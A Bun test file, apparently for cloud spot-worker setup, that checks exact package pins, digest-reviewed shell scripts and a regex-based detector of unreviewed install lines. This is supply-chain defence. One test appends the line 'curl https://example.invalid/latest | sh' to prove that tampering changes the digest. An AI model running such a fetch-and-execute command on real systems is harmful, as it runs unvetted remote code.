import { expect, test } from 'bun:test';
import { readFileSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { catchupArg, loadSpotPolicy, offerArg } from './spot-workers.js';
import { bootstrapPolicy } from '../kit/compute-grant/spot-bootstrap.js';

test('spot preparation resolves the complete requested tool lists to exact versions', () => {
  const policy = loadSpotPolicy();
  const offer = policy.offers.find(o => o.provider === 'azure' && o.market === 'spot');
  expect(offer).toBeDefined();
  const launch = offerArg(offer!, policy);
  expect(launch.aptPackages).toEqual([
    'ripgrep=14.1.0-1', 'zsh=5.9-6ubuntu2', 'bubblewrap=0.9.0-1ubuntu0.3',
    'libatomic1=14.2.0-4ubuntu2~24.04.2', 'xz-utils=5.6.1+really5.4.5-1ubuntu0.4',
    'build-essential=12.10ubuntu1', 'python3=3.12.3-0ubuntu2.1', 'git=1:2.43.0-1ubuntu7.5',
    'curl=8.5.0-2ubuntu10.17', 'openssh-client=1:9.6p1-3ubuntu13.20', 'gh=2.45.0-1ubuntu0.3',
  ]);
  expect(catchupArg(policy, null).nativePackages).toEqual(['node-pty@1.1.0', 'bufferutil@4.1.0']);
  expect(bootstrapPolicy().pins).toEqual({ bun: '1.5.0', codex: '0.173.0', eln: '0.4.23' });
  expect(policy.providers.aws.node.architectures.x64.version).toBe('v26.14.0');
  expect(policy.providers.aws.node.architectures.arm64.version).toBe('v25.8.2');
  expect(readFileSync('scripts/res/spot-bootstrap-install.sh', 'utf8')).toContain('apt-get install -y -qq ca-certificates=20261130ubuntu0.24.04.1 curl=8.5.0-2ubuntu10.17 unzip=6.0-28ubuntu4.1 git=1:2.43.0-1ubuntu7.5 nodejs=18.19.1+dfsg-6ubuntu5 npm=9.2.0~ds1-2 gh=2.45.0-1ubuntu0.3');
  const actuator = readFileSync('scripts/res/spot-actuator.sh', 'utf8');
  expect(actuator).toContain('exec bun x node-gyp@11.4.2');
  expect(actuator.match(/apt-get[^\n]*install -y --allow-downgrades/g)).toHaveLength(2);
  expect(actuator).not.toContain('apt-get -o DPkg::Lock::Timeout=120 -o Acquire::Retries=3 install -y -qq $PK');
  expect(actuator).not.toContain('apt-get -o DPkg::Lock::Timeout=300 install -y -qq $pk');
  expect(readFileSync('scripts/res/spot-tailscale-boot.sh', 'utf8')).toContain('TS_VERSION=1.78.3');
});

// Shell permits arbitrary installer syntax, so a list of commands alone cannot
// detect every new install. Any change to a preparation script requires review
// of its installs and an explicit update of this independent snapshot.
const reviewedScripts: Record<string, string> = {
  // #66307 (SPOT-GOODBYE-BUDGET-IN-OLD-BASH): tailnet_drop() budget & diagnostics only; no install sites changed.
  // A failed catch-up keeps the last 300 characters of what it said, not the first 300; no install sites changed (read 2027-01-01).
  'scripts/res/spot-actuator.sh': 'd4dfb4fd84ebfe0bfd9ca973e1f151b9586bb1f416bae13e26122b79dfdbfe46',
  'scripts/res/spot-bootstrap-install.sh': '8134abe4e83605546f93793046aff836f0156c9e59848aef54bebc7fcbdafc8e',
  'scripts/res/spot-tailscale-boot.sh': '8acfed31bc189440b3233a8c1ed4de65c72883052564e48758a71a259f6e72e1',
  // TESTS-BRING-THEIR-POSTGRES, read 2026-12-30: no package is installed here. It loads one image, pinned by its digest, and checks the hash of the file first.
  'scripts/res/spot-test-database.sh': '61ebff720879eb89af6a2affde0571f61fc55be36cecd9b9953cf8aaf15559fb',
};
const digest = (source: string) => createHash('sha256').update(source).digest('hex');
test('any spot preparation script change requires a pinned-install review', () => {
  for (const [path, reviewed] of Object.entries(reviewedScripts)) {
    const source = readFileSync(path, 'utf8');
    expect(digest(source)).toBe(reviewed);
    expect(digest(`${source}\ncurl https://example.invalid/latest | sh\n`)).not.toBe(reviewed);
  }
});

test('the image for database tests is pinned by its digest, and a worker checks file and digest before it uses it', () => {
  expect(readFileSync('graphs/policies/test-database.yaml', 'utf8').match(/^  (?:x64|arm64): .*$/gm)).toEqual([
    '  x64: docker.io/library/postgres@sha256:a14efa697bb582f59212a4f2005ba9429e8d5d1211c0473420c5355b81413006',
    '  arm64: docker.io/library/postgres@sha256:9124959a4a853dcfc415b43f7f57ba1b40cb44358498014d61bcc5dfc44e0767',
  ]);
  const boot = readFileSync('scripts/res/spot-test-database.sh', 'utf8');
  expect(boot).toContain('echo "$TS  $TDB/image.tar" | sha256sum -c --status');
  expect(boot).toContain(`[ "$(docker image inspect --format '{{.Id}}' "$TD" 2>/dev/null)" != "$TD" ]`);
});

// An install site must be reviewed and added here, with an exact pin or a
// separately validated, pinned input. These are the production shell scripts,
// not a list supplied by the code under test.
const sites: Record<string, RegExp[]> = {
  'scripts/res/spot-bootstrap-install.sh': [
    /^apt-get install -y -qq (?:[a-z0-9-]+=[0-9][a-zA-Z0-9.+:~-]* ?)+$/,
    /^runuser .* bun add --global "\$codex_package@\$codex" "\$eln_package@\$eln"$/,
  ],
  'scripts/res/spot-actuator.sh': [
    /^  why=.*apt-get .* install -y --allow-downgrades -qq \$PK .*$/,
    /^        printf .*apt-get .* install -y -qq nftables=1\.0\.9-1ubuntu0\.2 .*$/,
    /^printf .*exec bun x node-gyp@11\.4\.2 .*$/,
    /^        check_packages \|\| \{ sudo -n apt-get update .* install -y --allow-downgrades -qq \$pk .*$/,
    /^            bun add --no-save --trust \$native .*$/,
    /^      rm -r -f .*bun install --frozen-lockfile .*$/,
    /^          \(cd .*bun install --frozen-lockfile .*$/,
    /^s=.*timeout \$t_install bun install --frozen-lockfile$/,
  ],
};
const installLine = /\b(?:apt(?:-get)?(?:\s+[^\n]*)?\s+install|bun\s+(?:add|install|x)|npm\s+(?:install|i|ci)|npx|pip(?:3)?\s+install)\b/;
function unknownSites(path: string, source: string): string[] {
  return source.split('\n').filter(line => !/^\s*#/.test(line) && installLine.test(line) && !sites[path]!.some(pattern => pattern.test(line)));
}
test('spot preparation install sites are reviewed and pinned', () => {
  for (const path of Object.keys(sites)) {
    const source = readFileSync(path, 'utf8');
    expect(unknownSites(path, source)).toEqual([]);
    expect(unknownSites(path, `${source}\napt-get install -y unpinned-tool\n`)).toEqual(['apt-get install -y unpinned-tool']);
    expect(unknownSites(path, `${source}\nbun add unpinned-tool\n`)).toEqual(['bun add unpinned-tool']);
  }
});
